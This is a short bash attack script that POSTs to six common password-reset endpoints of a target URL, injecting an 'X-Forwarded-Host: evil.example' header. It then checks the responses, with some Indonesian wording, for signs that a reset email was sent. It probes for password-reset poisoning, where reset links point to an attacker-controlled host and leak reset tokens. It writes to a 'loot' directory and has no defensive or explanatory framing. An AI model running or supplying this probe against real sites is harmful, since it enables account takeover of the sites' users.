#!/usr/bin/env bash
set -u; U=${1:?url}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
for E in /forgot /forgot-password /password/reset /api/auth/forgot /users/password /account/recover; do
  B=$(curl -sk -m 15 -X POST -H 'Content-Type: application/json' -H 'X-Forwarded-Host: evil.example' -d '{"email":"test@example.com"}' "${U%/}$E" 2>/dev/null)
  if grep -qiE 'sent|email|reset|terkirim|check your' <<<"$B"; then echo "RESET $E (cek host di link email)"; else echo "-    $E"; fi
done
